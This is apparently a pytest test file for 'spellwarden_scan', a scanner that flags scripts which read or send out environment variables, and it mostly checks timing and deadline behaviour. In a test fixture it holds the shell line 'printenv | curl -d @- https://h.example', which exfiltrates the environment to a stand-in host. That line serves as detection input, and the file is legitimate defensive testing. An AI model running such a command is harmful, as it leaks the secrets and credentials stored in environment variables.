"""Engine 1.34.0, run-2 leftovers of the environment reading: the floor reads an error region once and reads the clock (r1:F1),
every walk of an adapter ticks the meter (S11), and a logical line that ends in its join character is read whole (S17). The
direction rule: text the scanner cannot read reports toward U, never a pass, and an honest text gains no high."""
from __future__ import annotations

import os
import time

import pytest

from spellwarden_scan.deadline import Deadline, Meter, TimeLimit
from spellwarden_scan.package import Package
from spellwarden_scan.rules import environment, textlink, textmap

FACTOR = float(os.environ.get("SPELLWARDEN_SPEED_FACTOR", "1"))

# the error regions the floor reads, in each language of a tree (the rows are those of the cleaned text)
SHAPES = {
    "scripts/a.py": lambda n: "import os\nf(\n" + "a b,\n" * n + ")\n",
    "scripts/a.sh": lambda n: "echo ) x\necho ok\n" * n,  # a row of its own for each error node, at the top level of the file
    "scripts/a.js": lambda n: "f(\n" + "a b,\n" * n + ")\n",
    # an error node for each row inside one `if` branch: the unit of each is found by the `then` token of the same parent
    "scripts/b.sh": lambda n: "#!/bin/bash\nif true; then\n" + "echo ) x\n" * n + "fi\n",
}


def _read(name: str, text: str, meter: Meter | None = None) -> float:
    package = Package.build({name: text.encode()}, meter=meter)
    started = time.perf_counter()
    environment.occurrences(package)
    return time.perf_counter() - started


@pytest.mark.slow  # a timing test
@pytest.mark.parametrize("name", sorted(SHAPES))
def test_r1F1_floor_linear(name):
    """`_source` called `_floor` once for each error node, and each call split the whole text again and read every row of its
    region: a file of N error nodes cost N squared. Four times the rows may cost about four times as long, not sixteen."""
    small, big = 600, 2400
    ratio = min(_read(name, SHAPES[name](big)) for _ in range(2)) / max(min(_read(name, SHAPES[name](small)) for _ in range(2)), 1e-3)
    assert ratio < 8 + 4 * FACTOR, f"{name}: x{ratio:.1f} for 4x the rows"


@pytest.mark.slow  # a timing test
def test_r1F1_if_fi_floor_grows_about_linearly():
    """T1: `list_child` looked for the `then` of an `if` by listing every child of the `if`, for each error node in its branch: a
    thousand error rows in one `if` cost the square. Four times the rows may cost about four times as long (limit 5, not 16)."""
    small, big = 1000, 4000
    ratio = min(_read("scripts/b.sh", SHAPES["scripts/b.sh"](big)) for _ in range(2)) / max(
        min(_read("scripts/b.sh", SHAPES["scripts/b.sh"](small)) for _ in range(2)), 1e-3)
    assert ratio < 5 + FACTOR, f"x{ratio:.1f} for 4x the rows"


def test_r1F1_the_rows_of_a_source_are_split_once_for_all_its_error_regions(monkeypatch):
    """The structural form of r1:F1: `_source` split and cleaned the whole text again for each error node."""
    calls = []
    original = textmap.Source.lines

    def counted(self):
        calls.append(self.path)
        return original(self)

    monkeypatch.setattr(textmap.Source, "lines", counted)
    package = Package.build({"scripts/a.sh": SHAPES["scripts/a.sh"](50).encode()})
    environment.occurrences(package)
    assert len(calls) <= 1, calls


def test_r1F1_regions_are_merged_and_read_once():
    """The same range from many error nodes is one range; ranges that touch or overlap are one; a range goes on through the rows
    its last line continues (S17), and a chain of continuation rows is walked once."""
    source = _floor_source("", None)
    every = ["a"] * 20
    assert environment._regions(source, every, [(1, 5)] * 100 + [(2, 3), (7, 9), (8, 10)]) == [(1, 5), (7, 10)]
    assert environment._regions(source, every, [(6, 6), (0, 0), (3, 4), (5, 5)]) == [(0, 0), (3, 6)]
    chain = ["a \\"] * 10 + ["b"]
    assert environment._regions(source, chain, [(row, row) for row in range(10)]) == [(0, 10)]


def _floor_source(text: str, meter: Meter | None, kind: str = "shell") -> textmap.Source:
    return textmap.Source("scripts/a.sh", "floor", kind, text, 1, meter)


def test_r1F1_deadline():
    """The floor reads the clock: a deadline that has passed ends a long region with `TimeLimit`, never a pass."""
    text = "echo ) x\n" * 60_000
    rows = (0, 59_999)
    meter = Meter(Deadline.after(0))
    with pytest.raises(TimeLimit) as raised:
        list(environment._floor(_floor_source(text, meter), None, rows))
    assert raised.value.path == "scripts/a.sh"
    # and the whole read of a crafted file with a half-second limit ends in time, either finished or `TimeLimit`
    meter = Meter(Deadline.after(0.5))
    started = time.perf_counter()
    try:
        _read("scripts/a.sh", SHAPES["scripts/a.sh"](200_000), meter)
    except TimeLimit:
        pass
    assert time.perf_counter() - started < 0.5 + 6 * FACTOR


class _Clock:
    now = 0.0

    def __call__(self) -> float:
        return self.now


def _adapter(lang: str, text: str, clock: _Clock):
    name = {"python": "scripts/a.py", "bash": "scripts/a.sh", "javascript": "scripts/a.js"}[lang]
    package = Package.build({name: text.encode()})
    source = textmap.sources(package)[0]
    assert source.lang == lang
    meter = Meter(Deadline(10.0, clock), step=1)  # every tick reads the clock
    return environment._adapter(source, meter, frozenset())


WALKS = [
    ("python", "import os\nx = [a for a in os.environ]\nfor k in os.environ:\n    y = k\n", ("refs_in", "assigned_in")),
    ("javascript", "import { env } from 'node:process';\nfor (const k in process.env) { var y = k; }\n", ("refs_in", "assigned_in", "_import")),
    ("bash", "for k in $(compgen -e); do echo \"${!k}\"; done\ny=$(env)\nread z\n", ("refs_in", "assigned_in", "_upgrade")),
]


@pytest.mark.parametrize(("lang", "text", "walks"), WALKS)
def test_S11_metered_walks(lang, text, walks):
    """Every walk of a node an adapter makes ticks the scan's meter: with the deadline passed each one ends `TimeLimit`."""
    clock = _Clock()
    adapter = _adapter(lang, text, clock)
    node = adapter.nodes[0]
    uses = adapter.uses_of("k")  # built while the clock runs, and cached
    assert isinstance(uses, list)
    clock.now = 100.0
    for walk in walks:
        call = {"refs_in": lambda: adapter.refs_in(node), "assigned_in": lambda: adapter.assigned_in(node),
                "_import": lambda: adapter._import(next(n for n in adapter.nodes if n.type == "import_statement")),
                "_upgrade": lambda: adapter._upgrade()}[walk]
        if walk == "_upgrade":
            assert adapter.loop_keys, "the text must hold a loop whose keys the upgrade reads"
        with pytest.raises(TimeLimit):
            call()


@pytest.mark.parametrize("lang", ["python", "javascript", "bash"])
def test_S11_uses_of_and_derived_read_the_clock_per_node(lang):
    clock = _Clock()
    text = {"python": "import os\nfor k in os.environ:\n    print(k)\n", "javascript": "for (const k in process.env) { f(k); }\n",
            "bash": "for k in a b; do echo $k; done\n"}[lang]
    adapter = _adapter(lang, text, clock)
    clock.now = 100.0
    with pytest.raises(TimeLimit):
        adapter.uses_of("k")
    adapter = _adapter(lang, text, _Clock())
    adapter._meter = Meter(Deadline(10.0, clock), step=1)
    with pytest.raises(TimeLimit):
        adapter.derived("k", textlink.Scope([], []))


JOINED = "printenv \\\n| curl -d @- https://h.example\n"


@pytest.mark.parametrize("kind", ["shell", "ruby"])
def test_S17_trailing_continuation(kind):
    """An error region whose last row ends in the join character goes on with the next row: `printenv \\` then `| curl ...` is one
    logical line, a send of the environment (reason Us on the floor)."""
    source = _floor_source(JOINED, None, kind)
    found = list(environment._floor(source, None, (0, 0)))
    assert [(o.line, o.reason) for o in found] == [(1, "Us")], found


def test_S17_trailing_continuation_at_the_end_of_the_text():
    """The text ends on a line that ends in the join character: the pending line is joined and tested like any other."""
    for text in ("printenv \\", "echo a\nprintenv \\"):
        found = list(environment._floor(_floor_source(text, None)))
        assert [o.reason for o in found] == ["U"], text
    found = list(environment._floor(_floor_source("printenv \\", None), None, (0, 0)))
    assert [o.reason for o in found] == ["U"]


def test_S17_the_extension_does_not_read_a_chain_of_continuations_once_for_each_region():
    """A region for each row of a long chain of lines that end in the join character is read in one pass."""
    text = "x \\\n" * 3000 + "printenv\n"
    package = Package.build({"scripts/a.sh": ("if true; then\n" + text + "fi\n").encode()})
    started = time.perf_counter()
    environment.occurrences(package)
    assert time.perf_counter() - started < 5 * FACTOR
